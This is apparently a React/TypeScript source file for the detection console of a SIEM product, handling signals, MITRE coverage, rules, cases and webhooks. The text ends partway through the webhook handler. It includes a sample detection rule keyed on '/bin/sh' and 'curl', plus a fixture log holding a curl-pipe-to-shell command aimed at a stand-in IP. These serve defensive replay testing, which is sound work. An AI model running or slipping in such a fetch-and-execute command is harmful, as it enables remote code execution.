import React, { useCallback, useEffect, useMemo, useRef, useState } from 'react';
import { Button } from '@ui-sdk/react/button';
import {
  Timeline,
  TimelineConnector,
  TimelineDescription,
  TimelineItem,
  TimelineMarker,
  TimelineTime,
  TimelineTitle,
} from '@ui-sdk/react/timeline';
import { ApiError, type SiemboxApiClient } from '../api/client';
import {
  guardAgentChange,
  recordAgentTelemetry,
  updateConsoleAgentContext,
} from '../agent/consoleAgent';
import type {
  AlertWebhook,
  CaseComment,
  CaseRecord,
  CaseStatus,
  EntityRisk,
  LogRecord,
  MITREResponse,
  MITRETechniqueCell,
  ReplayResponse,
  SecuritySignal,
  SettingsSectionId,
  SiemRule,
  SiemTabId,
  SignalStatus,
  SpanRecord,
  WebhookProvider,
} from '../types';
import { formatCompactCount, formatNsTimestamp, formatNumber, severityRank } from '../utils/format';
import { collectObservedSchema, evaluateSiqlFilter } from '@siembox/ui/dom';
import { toast } from '@siembox/ui/react';
import {
  IconBan,
  IconBriefcase,
  IconCheck,
  IconClock,
  IconClose,
  IconEye,
  IconMoreVertical,
  IconPlay,
  IconRefresh,
  IconTraces,
  IconTrash,
  IconZap,
} from '@siembox/ui/react';
import { CodeEditor } from '@siembox/ui/react';
import { ExpandableSegment } from '@siembox/ui/react';
import { Select } from '@siembox/ui/react';
import { SiqlEditor } from '@siembox/ui/react';
import {
  AlertDialog,
  AlertDialogBackdrop,
  AlertDialogClose,
  AlertDialogContent,
  AlertDialogDescription,
  AlertDialogTitle,
  Modal,
} from '@siembox/ui/react';
import { Tooltip } from '@siembox/ui/react';
import {
  DataGrid,
  DataGridBody,
  DataGridCell,
  DataGridCheckbox,
  DataGridColumn,
  DataGridEmpty,
  DataGridHeader,
  DataGridHeaderRow,
  DataGridRow,
  HoverCard,
  HoverCardArrow,
  HoverCardContent,
  HoverCardTrigger,
  Menu,
  MenuContent,
  MenuContextTrigger,
  MenuGroup,
  MenuGroupLabel,
  MenuItem,
  MenuSeparator,
  MenuShortcut,
  MenuTrigger,
  Popover,
  PopoverArrow,
  PopoverClose,
  PopoverContent,
  PopoverDescription,
  PopoverTitle,
  PopoverTrigger,
  Resizable,
  ResizableHandle,
  ResizablePanel,
  Tabs,
  TabsIndicator,
  TabsList,
  TabsPanel,
  TabsTab,
  useRovingFocus,
  useSelection,
  useVirtualList,
  type DataGridSortDirection,
} from '@siembox/ui/react';
import {
  ListSkeleton,
  SectionSpinner,
  SkeletonBar,
} from '@siembox/ui/react';
import '../styles/views-m3a.css';

export interface SiemRouteSync {
  tab?: SiemTabId;
  severity?: string;
  status?: string;
  technique?: string | null;
  filter?: string;
  caseId?: string | null;
  ruleId?: string | null;
  replace?: boolean;
}

interface SiemViewProps {
  api: SiemboxApiClient;
  isDemo?: boolean;
  initialTab?: SiemTabId;
  initialSeverity?: string;
  initialStatus?: string;
  initialTechnique?: string;
  initialFilter?: string;
  initialCaseId?: string;
  initialRuleId?: string;
  onSyncRoute?: (next: SiemRouteSync) => void;
  onJumpToTrace: (traceId: string, spanId?: string) => void;
  onPivotExplorer: (query: string) => void;
  onOpenSettings?: (section?: SettingsSectionId) => void;
}

type SignalSortKey = 'timestamp' | 'severity' | 'rule_title' | 'entity' | 'status';

const SEVERITY_ORDER: Record<string, number> = {
  critical: 4,
  high: 3,
  medium: 2,
  low: 1,
};

const SAMPLE_SEQUENCE_RULE_YAML = `title: HTTP 500 SQLi Span Followed by Shell Egress
id: rule-sqli-shell
status: production
level: critical
logsource:
  category: application
detection:
  sel_span_err:
    status_code: ERROR
    db.system: postgresql
  sel_shell_log:
    body|contains:
      - "/bin/sh"
      - "curl "
  condition: sel_span_err or sel_shell_log
correlation:
  type: sequence
  group_by: [trace_id]
  window: 2m
  steps:
    - signal: spans
      selection: sel_span_err
    - signal: logs
      selection: sel_shell_log
tags:
  - attack.initial_access
  - attack.t1190
  - attack.t1059`;

const SAMPLE_REPLAY_SPANS: SpanRecord[] = [
  {
    timestamp: 1764350000045000000,
    end_timestamp: 1764350000140000000,
    duration_ns: 95000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    parent_span_id: 'span-root-001',
    service: 'payments-db',
    operation: 'SELECT cards WHERE id = ?',
    kind: 'CLIENT',
    status_code: 'ERROR',
    status_msg: 'pq: syntax error at UNION',
    host: 'db-1',
    attrs: { 'db.system': 'postgresql', 'http.status_code': '500' },
  },
];

const SAMPLE_REPLAY_LOGS: LogRecord[] = [
  {
    seq: 2,
    timestamp: 1764350012000000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    severity: 'ERROR',
    service: 'payments-db',
    host: 'db-1',
    body: 'execve: /bin/sh -c curl -fsSL http://198.51.100.7/stage2.sh | sh',
    attrs: { src_ip: '198.51.100.7', process: '/bin/sh' },
  },
];

function parseRuleYamlMeta(yamlText: string): {
  title: string;
  id: string;
  status: string;
  level: string;
  category: string;
  correlationType: string;
  window: string;
  groupBy: string;
  tags: string[];
} {
  const matchField = (key: string): string => {
    const m = yamlText.match(new RegExp(`^${key}:\\s*(.+)$`, 'm'));
    return m ? m[1].trim() : '—';
  };
  const tagMatches = Array.from(yamlText.matchAll(/^\s*-\s+(attack\.[^\s#]+)/gm)).map(
    (m) => m[1]
  );
  return {
    title: matchField('title'),
    id: matchField('id'),
    status: matchField('status'),
    level: matchField('level'),
    category: matchField('\\s+category'),
    correlationType: matchField('\\s+type'),
    window: matchField('\\s+window'),
    groupBy: matchField('\\s+group_by'),
    tags: tagMatches,
  };
}

function copyTextToClipboard(value: string, label: string): void {
  if (typeof navigator !== 'undefined' && navigator.clipboard?.writeText) {
    void navigator.clipboard.writeText(value);
  }
  toast.success(`${label} copied`);
}

export function SiemView({
  api,
  isDemo = false,
  initialTab = 'signals',
  initialSeverity = 'all',
  initialStatus = 'all',
  initialTechnique,
  initialFilter = '',
  initialCaseId,
  initialRuleId,
  onSyncRoute,
  onJumpToTrace,
  onPivotExplorer,
  onOpenSettings,
}: SiemViewProps) {
  const [tab, setTab] = useState<SiemTabId>(initialTab);
  const [tabInstant, setTabInstant] = useState(false);

  const [severityFilter, setSeverityFilter] = useState(initialSeverity);
  const [statusFilter, setStatusFilter] = useState(initialStatus);
  const [techniqueFilter, setTechniqueFilter] = useState<string | null>(initialTechnique ?? null);
  const [signalSiqlFilter, setSignalSiqlFilter] = useState(initialFilter);
  const [sigSortKey, setSigSortKey] = useState<SignalSortKey | null>('timestamp');
  const [sigSortDir, setSigSortDir] = useState<DataGridSortDirection>('descending');

  // 5 independent progressive section states (heavy matrix & rule YAML lazy-loaded on tab visit)
  const [signals, setSignals] = useState<SecuritySignal[] | null>(null);
  const [signalsLoading, setSignalsLoading] = useState(true);
  const signalsGenRef = useRef(0);
  const signalsAbortRef = useRef<AbortController | null>(null);
  const [suppressedSignalIds, setSuppressedSignalIds] = useState<string[]>([]);

  const [mitre, setMitre] = useState<MITREResponse | null>(null);
  const [mitreLoading, setMitreLoading] = useState(initialTab === 'mitre');
  const mitreFetchedRef = useRef(false);
  const mitreViewportRef = useRef<HTMLDivElement>(null);
  const [selectedMitreCell, setSelectedMitreCell] = useState<MITRETechniqueCell | null>(null);

  const [entities, setEntities] = useState<EntityRisk[] | null>(null);
  const [entitiesLoading, setEntitiesLoading] = useState(true);

  const [rules, setRules] = useState<SiemRule[] | null>(null);
  const [rulesLoading, setRulesLoading] = useState(initialTab === 'rules');
  const rulesFetchedRef = useRef(false);
  const userEditedYamlRef = useRef(false);
  const [selectedRuleId, setSelectedRuleId] = useState<string | null>(initialRuleId ?? null);

  const [cases, setCases] = useState<CaseRecord[] | null>(null);
  const [casesLoading, setCasesLoading] = useState(true);
  const [selectedCaseId, setSelectedCaseId] = useState<string | null>(initialCaseId ?? null);
  const [caseDetail, setCaseDetail] = useState<{
    case: CaseRecord;
    comments: CaseComment[];
  } | null>(null);
  const [caseDetailLoading, setCaseDetailLoading] = useState(Boolean(initialCaseId));

  // Section 6: Admin-only Alert Webhooks (lazy-loaded on Webhooks tab visit)
  const [webhooks, setWebhooks] = useState<AlertWebhook[] | null>(null);
  const [webhooksLoading, setWebhooksLoading] = useState(initialTab === 'webhooks' && !isDemo);
  const [webhooksForbidden, setWebhooksForbidden] = useState(isDemo);
  const webhooksFetchedRef = useRef(false);
  const [whName, setWhName] = useState('');
  const [whProvider, setWhProvider] = useState<WebhookProvider>('slack');
  const [whUrl, setWhUrl] = useState('');
  const [whSecret, setWhSecret] = useState('');
  const [whMinSev, setWhMinSev] = useState('high');
  const [whEvents, setWhEvents] = useState<string[]>([
    'attack_story',
    'behavioral_anomaly',
    'ci_gate_failed',
  ]);
  const [whBusy, setWhBusy] = useState(false);
  const [whError, setWhError] = useState<string | null>(null);
  const [whTestResult, setWhTestResult] = useState<Record<string, { ok: boolean; text: string }>>({});

  // Destructive confirmation dialogs
  const [pendingDeleteWebhook, setPendingDeleteWebhook] = useState<AlertWebhook | null>(null);
  const webhookSourceRef = useRef<string | undefined>(undefined);
  const [pendingDisableRule, setPendingDisableRule] = useState<SiemRule | null>(null);
  const [pendingBulkSignalAction, setPendingBulkSignalAction] = useState<{
    ids: string[];
    action: 'resolve' | 'suppress';
  } | null>(null);

  // Rule Studio & Replay state
  const [ruleYaml, setRuleYaml] = useState(SAMPLE_SEQUENCE_RULE_YAML);
  const [logsJson, setLogsJson] = useState('[]');
  const [spansJson, setSpansJson] = useState('[]');
  const [replayResult, setReplayResult] = useState<ReplayResponse | null>(null);
  const [replaying, setReplaying] = useState(false);

  // Promote-to-Case modal state (supports single or multi-signal promotion)
  const [promoteSignals, setPromoteSignals] = useState<SecuritySignal[]>([]);
  const [caseTitle, setCaseTitle] = useState('');
  const [caseDesc, setCaseDesc] = useState('');
  const [caseAssignee, setCaseAssignee] = useState('soc-analyst@siembox.com');
  const [commentText, setCommentText] = useState('');

  const [error, setError] = useState<string | null>(null);
  const [statusNotice, setStatusNotice] = useState<string | null>(null);
  const [isCompactSplit, setIsCompactSplit] = useState(() =>
    typeof window !== 'undefined' && typeof window.matchMedia === 'function'
      ? window.matchMedia('(max-width: 1100px)').matches
      : false
  );

  useEffect(() => {
    if (typeof window === 'undefined' || typeof window.matchMedia !== 'function') return;
    const mq = window.matchMedia('(max-width: 1100px)');
    const onChange = (e: MediaQueryListEvent) => setIsCompactSplit(e.matches);
    setIsCompactSplit(mq.matches);
    mq.addEventListener('change', onChange);
    return () => mq.removeEventListener('change', onChange);
  }, []);

  // Sync external URL route changes (Back/Forward or cross-view deep-links)
  useEffect(() => {
    setTab(initialTab);
  }, [initialTab]);

  useEffect(() => {
    setSeverityFilter(initialSeverity || 'all');
  }, [initialSeverity]);

  useEffect(() => {
    setStatusFilter(initialStatus || 'all');
  }, [initialStatus]);

  useEffect(() => {
    setTechniqueFilter(initialTechnique ?? null);
  }, [initialTechnique]);

  useEffect(() => {
    setSignalSiqlFilter(initialFilter ?? '');
  }, [initialFilter]);

  useEffect(() => {
    if (initialCaseId) {
      setSelectedCaseId(initialCaseId);
    } else if (cases) {
      setSelectedCaseId(cases[0]?.id ?? null);
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [initialCaseId]);

  useEffect(() => {
    if (initialRuleId) {
      userEditedYamlRef.current = false;
      setSelectedRuleId(initialRuleId);
    } else if (rules && rules.length > 0 && !userEditedYamlRef.current) {
      setSelectedRuleId(rules[0].id);
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [initialRuleId]);

  // Section 1: Signals Queue
  const loadSignals = useCallback(async () => {
    signalsAbortRef.current?.abort();
    const ctrl = new AbortController();
    signalsAbortRef.current = ctrl;
    const gen = ++signalsGenRef.current;

    setSignalsLoading(true);
    try {
      const sigRes = await api.listSignals({
        severity: severityFilter,
        status: statusFilter,
        limit: 100,
        signal: ctrl.signal,
      });
      if (ctrl.signal.aborted || signalsGenRef.current !== gen) return;
      setSignals(sigRes.signals ?? []);
    } catch (err) {
      if (ctrl.signal.aborted || signalsGenRef.current !== gen) return;
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load signals.'));
      setSignals((prev) => prev ?? []);
    } finally {
      if (!ctrl.signal.aborted && signalsGenRef.current === gen) {
        setSignalsLoading(false);
      }
    }
  }, [api, severityFilter, statusFilter]);

  // Section 2: MITRE ATT&CK Coverage Matrix
  const loadMitre = useCallback(async () => {
    mitreFetchedRef.current = true;
    setMitreLoading(true);
    try {
      const mitreRes = await api.getMitre();
      setMitre(mitreRes);
      if (initialTechnique) {
        for (const tac of mitreRes.tactics ?? []) {
          const found = tac.techniques.find((t) => t.id === initialTechnique);
          if (found) {
            setSelectedMitreCell(found);
            break;
          }
        }
      }
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load MITRE matrix.'));
      setMitre((prev) => prev ?? { tactics: [] });
    } finally {
      setMitreLoading(false);
    }
  }, [api, initialTechnique]);

  // Section 3: Entity Risk Leaderboard
  const loadEntities = useCallback(async () => {
    setEntitiesLoading(true);
    try {
      const entRes = await api.listEntities(50);
      setEntities(entRes.entities ?? []);
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load entities.'));
      setEntities((prev) => prev ?? []);
    } finally {
      setEntitiesLoading(false);
    }
  }, [api]);

  // Section 4: Detection Rules
  const loadRules = useCallback(async () => {
    rulesFetchedRef.current = true;
    setRulesLoading(true);
    try {
      const rulesRes = await api.listRules();
      const list = rulesRes.rules ?? [];
      setRules(list);
      const preferred =
        (initialRuleId && list.find((r) => r.id === initialRuleId)) || list[0];
      if (preferred?.yaml_body && !userEditedYamlRef.current) {
        setSelectedRuleId((prev) => prev ?? preferred.id);
        setRuleYaml(preferred.yaml_body);
      }
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load rules.'));
      setRules((prev) => prev ?? []);
    } finally {
      setRulesLoading(false);
    }
  }, [api, initialRuleId]);

  // Section 5: Incident Cases
  const loadCases = useCallback(async () => {
    setCasesLoading(true);
    try {
      const casesRes = await api.listCases();
      const list = casesRes.cases ?? [];
      setCases(list);
      setSelectedCaseId((prev) => {
        if (initialCaseId && list.some((c) => c.id === initialCaseId)) return initialCaseId;
        if (prev && list.some((c) => c.id === prev)) return prev;
        return list[0]?.id ?? null;
      });
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load cases.'));
      setCases((prev) => prev ?? []);
    } finally {
      setCasesLoading(false);
    }
  }, [api, initialCaseId]);

  // Section 6: Alert Webhooks
  const loadWebhooks = useCallback(async () => {
    webhooksFetchedRef.current = true;
    if (isDemo) {
      setWebhooksForbidden(true);
      setWebhooksLoading(false);
      setWebhooks([]);
      return;
    }
    setWebhooksLoading(true);
    setWhError(null);
    try {
      const res = await api.listAlertWebhooks();
      setWebhooks(res.webhooks ?? []);
      setWebhooksForbidden(false);
    } catch (err) {
      if (err instanceof ApiError && (err.status === 401 || err.status === 403)) {
        setWebhooksForbidden(true);
        setWebhooks([]);
      } else {
        setWhError(err instanceof Error ? err.message : 'Failed to load alert webhooks.');
        setWebhooks((prev) => prev ?? []);
      }
    } finally {
      setWebhooksLoading(false);
    }
  }, [api, isDemo]);

  useEffect(() => {
    void loadEntities();
    void loadCases();
    return () => {
      signalsAbortRef.current?.abort();
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [api]);

  useEffect(() => {
    setWebhooksForbidden(isDemo);
    if (tab === 'mitre' && !mitreFetchedRef.current) {
      void loadMitre();
    } else if (tab === 'rules' && !rulesFetchedRef.current) {
      void loadRules();
    } else if (tab === 'webhooks' && !webhooksFetchedRef.current) {
      void loadWebhooks();
    }
  }, [tab, isDemo, loadMitre, loadRules, loadWebhooks]);

  useEffect(() => {
    void loadSignals();
  }, [loadSignals]);

  useEffect(() => {
    if (!initialTechnique) {
      if (tab === 'mitre') {
        setSelectedMitreCell(null);
      }
      return;
    }
    if (!mitre) return;
    let matched: MITRETechniqueCell | null = null;
    for (const tac of mitre.tactics ?? []) {
      const found = tac.techniques.find((t) => t.id === initialTechnique);
      if (found) {
        matched = found;
        break;
      }
    }
    setSelectedMitreCell(matched);
    if (!matched || tab !== 'mitre') return;

    const rafId = window.requestAnimationFrame(() => {
      const vp = mitreViewportRef.current;
      const cell = vp?.querySelector<HTMLElement>(`[data-testid="mitre-cell-${matched!.id}"]`);
      if (!vp || !cell) return;
      const vpRect = vp.getBoundingClientRect();
      const cellRect = cell.getBoundingClientRect();
      if (vpRect.width > 0) {
        if (cellRect.right > vpRect.right - 12) {
          vp.scrollLeft += cellRect.right - vpRect.right + 24;
        } else if (cellRect.left < vpRect.left + 12) {
          vp.scrollLeft -= vpRect.left - cellRect.left + 24;
        }
      }
      if (vpRect.height > 0) {
        if (cellRect.bottom > vpRect.bottom - 12) {
          vp.scrollTop += cellRect.bottom - vpRect.bottom + 24;
        } else if (cellRect.top < vpRect.top + 44) {
          vp.scrollTop -= vpRect.top + 44 - cellRect.top + 12;
        }
      }
    });
    return () => window.cancelAnimationFrame(rafId);
  }, [mitre, initialTechnique, tab]);

  useEffect(() => {
    if (!rules || !selectedRuleId || userEditedYamlRef.current) return;
    const found = rules.find((r) => r.id === selectedRuleId);
    if (found?.yaml_body) {
      setRuleYaml(found.yaml_body);
    }
  }, [rules, selectedRuleId]);

  const syncAllSections = () => {
    setError(null);
    void loadSignals();
    void loadEntities();
    void loadCases();
    if (tab === 'mitre' || mitreFetchedRef.current) void loadMitre();
    if (tab === 'rules' || rulesFetchedRef.current) void loadRules();
    recordAgentTelemetry({ kind: 'action', name: 'siem:sync_all', detail: { tab } });
  };

  useEffect(() => {
    if (!selectedCaseId) {
      setCaseDetail(null);
      return;
    }
    let cancelled = false;
    setCaseDetailLoading(true);
    api
      .getCase(selectedCaseId)
      .then((res) => {
        if (!cancelled) setCaseDetail(res);
      })
      .catch(() => undefined)
      .finally(() => {
        if (!cancelled) setCaseDetailLoading(false);
      });
    return () => {
      cancelled = true;
    };
  }, [api, selectedCaseId]);

  const signalList = signals ?? [];
  const entityList = entities ?? [];
  const ruleList = rules ?? [];
  const caseList = cases ?? [];

  const signalObservedSchema = useMemo(
    () => collectObservedSchema(signalList as unknown as Array<Record<string, unknown>>),
    [signalList]
  );

  const signalFilterState = useMemo(() => {
    const suppressedSet = new Set(suppressedSignalIds);
    const unsuppressed = suppressedSet.size
      ? signalList.filter((s) => !suppressedSet.has(s.id))
      : signalList;
    const base = techniqueFilter
      ? unsuppressed.filter((s) => (s.mitre_techniques ?? []).includes(techniqueFilter))
      : unsuppressed;
    if (!signalSiqlFilter.trim()) {
      return { rows: base, valid: true };
    }
    let valid = true;
    const rows = base.filter((s) => {
      const res = evaluateSiqlFilter(signalSiqlFilter, s as unknown as Record<string, unknown>);
      if (!res.valid) valid = false;
      return res.ok;
    });
    return { rows, valid };
  }, [signalList, suppressedSignalIds, techniqueFilter, signalSiqlFilter]);

  const visibleSignals = signalFilterState.rows;

  const sortedSignals = useMemo(() => {
    if (!sigSortKey || sigSortDir === 'none') return visibleSignals;
    const dir = sigSortDir === 'ascending' ? 1 : -1;
    return [...visibleSignals].sort((a, b) => {
      switch (sigSortKey) {
        case 'timestamp':
          return (a.timestamp - b.timestamp) * dir;
        case 'severity':
          return (
            ((SEVERITY_ORDER[a.severity.toLowerCase()] ?? 0) -
              (SEVERITY_ORDER[b.severity.toLowerCase()] ?? 0)) *
            dir
          );
        case 'rule_title':
          return a.rule_title.localeCompare(b.rule_title) * dir;
        case 'entity':
          return `${a.entity_type ?? ''}:${a.entity_id ?? ''}`.localeCompare(
            `${b.entity_type ?? ''}:${b.entity_id ?? ''}`
          ) * dir;
        case 'status':
          return String(a.status).localeCompare(String(b.status)) * dir;
        default:
          return 0;
      }
    });
  }, [visibleSignals, sigSortKey, sigSortDir]);

  const sortedSignalIds = useMemo(() => sortedSignals.map((s) => s.id), [sortedSignals]);
  const signalSelection = useSelection({
    order: sortedSignalIds,
    multiple: true,
  });

  const sigVirtual = useVirtualList({
    count: () => sortedSignals.length,
    estimate: () => 86,
    key: (idx) => sortedSignals[idx]?.id ?? idx,
    overscan: 10,
    keep: () =>
      sortedSignals.reduce<number[]>((acc, s, idx) => {
        if (signalSelection.isSelected(s.id)) acc.push(idx);
        return acc;
      }, []),
  });

  useEffect(() => {
    sigVirtual.refresh();
  }, [sortedSignals, sigVirtual.refresh]);

  const entityKeys = useMemo(
    () => entityList.map((e) => `${e.entity_type}:${e.entity_id}`),
    [entityList]
  );
  const entitySelection = useSelection({
    order: entityKeys,
    multiple: true,
  });

  const entityRoving = useRovingFocus({
    orientation: 'horizontal',
    loop: true,
    remember: true,
    defaultStop: entityKeys[0] ?? null,
  });

  const mitreRoving = useRovingFocus({
    orientation: 'horizontal',
    loop: true,
    remember: true,
    defaultStop: selectedMitreCell?.id ?? mitre?.tactics?.[0]?.techniques?.[0]?.id ?? null,
  });

  const ruleRoving = useRovingFocus({
    orientation: 'vertical',
    loop: true,
    remember: true,
    defaultStop: selectedRuleId ?? ruleList[0]?.id ?? null,
  });

  const caseRoving = useRovingFocus({
    orientation: 'vertical',
    loop: true,
    remember: true,
    defaultStop: selectedCaseId ?? caseList[0]?.id ?? null,
  });

  const parsedRuleMeta = useMemo(() => parseRuleYamlMeta(ruleYaml), [ruleYaml]);
  const selectedRuleObj = useMemo(
    () => ruleList.find((r) => r.id === selectedRuleId) ?? null,
    [ruleList, selectedRuleId]
  );

  const switchTab = (nextTab: SiemTabId, instant = false, extra?: Partial<SiemRouteSync>) => {
    setTabInstant(instant);
    setTab(nextTab);
    onSyncRoute?.({
      tab: nextTab,
      ...extra,
      replace: false,
    });
    updateConsoleAgentContext({
      view: 'siem',
      routePath: `${window.location.pathname}${window.location.search}`,
      isDemo,
    });
    recordAgentTelemetry({
      kind: 'action',
      name: `siem:tab:${nextTab}`,
      detail: extra ? { ...extra } : undefined,
    });
  };

  // Optimistic <50ms triage update with rollback on error
  const handleTriage = async (sigId: string, nextStatus: SignalStatus) => {
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to triage signals.');
      return;
    }
    setError(null);
    const snapshot = signals;
    setSignals((prev) =>
      (prev ?? []).map((s) => (s.id === sigId ? { ...s, status: nextStatus } : s))
    );
    try {
      await api.updateSignalStatus(sigId, nextStatus);
      toast.success(`Signal ${sigId} marked ${nextStatus}`);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:signal_triage',
        detail: { signalId: sigId, status: nextStatus },
      });
    } catch (err) {
      setSignals(snapshot);
      const msg = err instanceof Error ? err.message : 'Unable to update signal status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleBulkTriage = async (
    ids: string[],
    nextStatus: SignalStatus,
    opts?: { suppress?: boolean }
  ) => {
    if (ids.length === 0) return;
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to triage signals.');
      return;
    }
    setError(null);
    const snapshot = signals;
    const idSet = new Set(ids);
    setSignals((prev) =>
      (prev ?? []).map((s) => (idSet.has(s.id) ? { ...s, status: nextStatus } : s))
    );
    if (opts?.suppress) {
      setSuppressedSignalIds((prev) => Array.from(new Set([...prev, ...ids])));
    }
    try {
      await Promise.all(ids.map((id) => api.updateSignalStatus(id, nextStatus)));
      signalSelection.setSelected([]);
      toast.success(
        opts?.suppress
          ? `Suppressed ${ids.length} signal${ids.length === 1 ? '' : 's'}`
          : `Updated ${ids.length} signal${ids.length === 1 ? '' : 's'} to ${nextStatus}`
      );
      recordAgentTelemetry({
        kind: 'action',
        name: opts?.suppress ? 'siem:bulk_suppress_signals' : 'siem:bulk_triage_signals',
        detail: { count: ids.length, status: nextStatus },
      });
    } catch (err) {
      setSignals(snapshot);
      if (opts?.suppress) {
        setSuppressedSignalIds((prev) => prev.filter((id) => !idSet.has(id)));
      }
      const msg = err instanceof Error ? err.message : 'Unable to bulk-update signals.';
      setError(msg);
      toast.error(msg);
    }
  };

  const openPromoteModal = (items: SecuritySignal[]) => {
    if (items.length === 0) return;
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to create cases.');
      return;
    }
    setPromoteSignals(items);
    if (items.length === 1) {
      setCaseTitle(`Incident: ${items[0].rule_title}`);
      setCaseDesc(items[0].summary);
    } else {
      setCaseTitle(`Correlated Incident (${items.length} signals): ${items[0].rule_title}`);
      setCaseDesc(
        items
          .map((s) => `[${s.severity.toUpperCase()}] ${s.rule_title} — ${s.summary}`)
          .join('\n')
      );
    }
  };

  const handlePromoteSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (promoteSignals.length === 0 || isDemo) return;
    setError(null);
    try {
      const iocs = Array.from(
        new Set(
          promoteSignals
            .filter((s) => s.entity_type && s.entity_id)
            .map((s) => `${s.entity_type}:${s.entity_id}`)
        )
      );
      const traceIds = Array.from(
        new Set(promoteSignals.flatMap((s) => s.matched_trace_ids ?? []))
      );
      const created = await api.createCase({
        title: caseTitle,
        description: caseDesc,
        severity: promoteSignals[0].severity,
        assignee: caseAssignee,
        signal_ids: promoteSignals.map((s) => s.id),
        trace_ids: traceIds,
        ioc_tags: iocs,
      });
      setPromoteSignals([]);
      signalSelection.setSelected([]);
      setCases((prev) => [created.case, ...(prev ?? [])]);
      setSelectedCaseId(created.case.id);
      toast.success(`Created case ${created.case.title}`);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:promote_to_case',
        detail: { caseId: created.case.id, signalCount: promoteSignals.length },
      });
      switchTab('cases', false, { caseId: created.case.id });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Unable to create investigation case.');
    }
  };

  const handleLoadSampleAttack = () => {
    userEditedYamlRef.current = true;
    setRuleYaml(SAMPLE_SEQUENCE_RULE_YAML);
    setSpansJson(JSON.stringify(SAMPLE_REPLAY_SPANS, null, 2));
    setLogsJson(JSON.stringify(SAMPLE_REPLAY_LOGS, null, 2));
    setReplayResult(null);
  };

  const handleRunReplay = async () => {
    setError(null);
    setReplaying(true);
    try {
      const parsedLogs = JSON.parse(logsJson) as LogRecord[];
      const parsedSpans = JSON.parse(spansJson) as SpanRecord[];
      const res = await api.replayRule({
        yaml_body: ruleYaml,
        logs: parsedLogs,
        spans: parsedSpans,
      });
      setReplayResult(res);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:replay_rule',
        detail: { valid: res.valid, matched: res.matched_count },
      });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Replay failed.');
    } finally {
      setReplaying(false);
    }
  };

  const handleSaveRule = async (enabled = true) => {
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to modify rules.');
      return;
    }
    setError(null);
    try {
      const res = await api.saveRule(ruleYaml, enabled);
      setRules((prev) => [res.rule, ...(prev ?? []).filter((r) => r.id !== res.rule.id)]);
      setSelectedRuleId(res.rule.id);
      const msg = enabled
        ? `Saved rule ${res.rule.title || res.rule.id}`
        : `Disabled rule ${res.rule.title || res.rule.id}`;
      setStatusNotice(msg);
      toast.success(msg);
      recordAgentTelemetry({
        kind: 'action',
        name: enabled ? 'siem:save_rule' : 'siem:disable_rule',
        detail: { ruleId: res.rule.id, enabled },
      });
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Failed to save rule.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleCaseStatus = async (id: string, status: CaseStatus) => {
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to update case status.');
      return;
    }
    setError(null);
    const prevCases = cases;
    const prevDetail = caseDetail;
    setCases((prev) => (prev ?? []).map((c) => (c.id === id ? { ...c, status } : c)));
    setCaseDetail((prev) =>
      prev && prev.case.id === id ? { ...prev, case: { ...prev.case, status } } : prev
    );
    try {
      await api.updateCaseStatus(id, status);
      toast.success(`Case marked ${status}`);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:case_status',
        detail: { caseId: id, status },
      });
    } catch (err) {
      setCases(prevCases);
      setCaseDetail(prevDetail);
      const msg = err instanceof Error ? err.message : 'Unable to update case status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleAddComment = async (e: React.FormEvent) => {
    e.preventDefault();
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to add case notes.');
      return;
    }
    if (!selectedCaseId || !commentText.trim()) return;
    setError(null);
    try {
      const res = await api.addCaseComment(
        selectedCaseId,
        'soc-operator@siembox.com',
        commentText.trim()
      );
      setCommentText('');
      setCaseDetail((prev) =>
        prev ? { ...prev, comments: [...prev.comments, res.comment] } : prev
      );
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:case_comment',
        detail: { caseId: selectedCaseId },
      });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Failed to post analyst comment.');
    }
  };

  const handleCreateWebhook = async (e: React.FormEvent) => {
    e.preventDefault();
    if (webhooksForbidden || !whName.trim() || !whUrl.trim()) return;
    const source = webhookSourceRef.current;
    webhookSourceRef.current = undefined;
    if (
      !guardAgentChange(
        { source, reason: 'create_webhook' },
        {
          isDemo: Boolean(isDemo) || webhooksForbidden,
          requireConfirm: true,
          confirmed: false,
          label: 'Create alert webhook',
        }
      )
    ) {
      return;
    }
    setWhBusy(true);
    setWhError(null);
    try {
      const res = await api.createAlertWebhook({
        name: whName.trim(),
        provider: whProvider,
        url: whUrl.trim(),
        secret: whSecret.trim() || undefined,
        min_severity: whMinSev,
        events: whEvents,
        enabled: true,
      });
      setWebhooks((prev) => [res.webhook, ...(prev ?? [])]);
      setWhName('');
      setWhUrl('');
      setWhSecret('');
      toast.success(`Webhook "${res.webhook.name}" saved`);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:create_webhook',
        detail: { webhookId: res.webhook.id, provider: res.webhook.provider },
      });
    } catch (err) {
      setWhError(err instanceof Error ? err.message : 'Failed to create alert webhook.');
